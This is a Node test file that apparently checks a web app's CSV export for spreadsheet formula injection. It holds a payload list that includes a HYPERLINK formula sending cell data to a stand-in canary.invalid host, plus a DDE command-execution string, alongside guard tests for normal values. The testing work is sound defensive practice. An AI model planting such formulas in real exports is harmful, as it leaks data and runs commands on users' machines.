// R1-01 (Swarm Attacker, PROVE) — M4: the Ask page's CSV export carries spreadsheet formulas.
//
// Run:  node --test frontend/tests/csv-injection.test.mjs   (Node's built-in runner; no new dependency)
//
// `toCsv` lives inside frontend/src/pages/Ask.jsx and isn't exported, and a .jsx file
// can't be imported by plain Node. So this test reads the REAL source, cuts out the
// `function toCsv(...) {...}` block and evaluates it. It therefore tests the live code
// and turns green when Ask.jsx is fixed. If the fix moves toCsv to its own module
// (e.g. src/lib/csv.js), export it there and the loader below picks it up first.
//
// Tests marked "guard" pass today; tests marked "M4" FAIL today and must PASS once fixed.
// Fake data only; the URL is a .invalid canary.
import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync, existsSync } from "node:fs";
import { fileURLToPath, pathToFileURL } from "node:url";
import { dirname, join } from "node:path";

const SRC = join(dirname(fileURLToPath(import.meta.url)), "..", "src");

async function loadToCsv() {
  const lib = join(SRC, "lib", "csv.js");
  if (existsSync(lib)) {
    const mod = await import(pathToFileURL(lib).href);
    if (typeof mod.toCsv === "function") return mod.toCsv;
  }
  const source = readFileSync(join(SRC, "pages", "Ask.jsx"), "utf8");
  const start = source.indexOf("function toCsv(");
  assert.ok(start >= 0, "toCsv not found in Ask.jsx or src/lib/csv.js — update this loader");
  let depth = 0, end = -1;
  for (let i = source.indexOf("{", start); i < source.length; i++) {
    if (source[i] === "{") depth++;
    else if (source[i] === "}" && --depth === 0) { end = i + 1; break; }
  }
  // The block references only its arguments and helpers defined inside it.
  return new Function(`${source.slice(start, end)}\nreturn toCsv;`)();
}
const toCsv = await loadToCsv();

// One column, one row -> the single exported cell, unquoted/unescaped as a spreadsheet would.
function cell(value, column = "Description") {
  const out = toCsv([column], [[value]]);
  const body = out.slice(out.indexOf("\n") + 1);
  return body.startsWith('"') && body.endsWith('"') ? body.slice(1, -1).replace(/""/g, '"') : body;
}
const RISKY_FIRST = new Set(["=", "+", "-", "@", "\t", "\r"]);

// The playbook's cell list (attacker/playbooks/outputs.md), as a bank memo / vendor name.
const PAYLOADS = [
  '=HYPERLINK("http://canary.invalid/?leak="&A1,"Refund")',
  "+1+1",
  "-2+3",
  "@SUM(1)",
  "\t=1+1",
  "\r=1+1",
  "=cmd|' /C calc'!A0",
];

for (const p of PAYLOADS) {
  test(`M4: text cell ${JSON.stringify(p)} is neutralized`, () => {
    const c = cell(p);
    assert.ok(!RISKY_FIRST.has(c[0]),
      `exported cell starts with ${JSON.stringify(c[0])}: ${JSON.stringify(c)}`);
    assert.ok(c.includes(p.trim()), `payload text was dropped: ${JSON.stringify(c)}`);
  });
}

test("M4: a carriage return inside a cell can't start a new spreadsheet row", () => {
  const out = toCsv(["Description"], [["CANARY SHOP\r=1+1"]]);
  const body = out.slice(out.indexOf("\n") + 1);
  assert.ok(body.startsWith('"'), `cell with \\r is not quoted: ${JSON.stringify(body)}`);
});

// ---- normal use that must keep working (guards: pass today, must still pass after the fix)

test("guard: a negative amount (number) stays a plain number", () => {
  assert.equal(cell(-12.5, "Amount"), "-12.5");
});

test("guard: a negative amount sent as text stays a plain number", () => {
  assert.equal(cell("-12.50", "Amount"), "-12.50");
});

test("guard: positive amounts and dates are untouched", () => {
  assert.equal(cell(1234.56, "Balance"), "1234.56");
  assert.equal(cell("2026-11-01", "Date"), "2026-11-01");
});

test("guard: a vendor named -Mart stays readable", () => {
  assert.ok(cell("-Mart").includes("-Mart"));
});

test("guard: commas, quotes and newlines are still quoted correctly", () => {
  const out = toCsv(["Date", "Description", "Amount"], [["2026-11-01", 'CANARY "A", B\nC', -3]]);
  assert.equal(out, 'Date,Description,Amount\n2026-11-01,"CANARY ""A"", B\nC",-3');
});
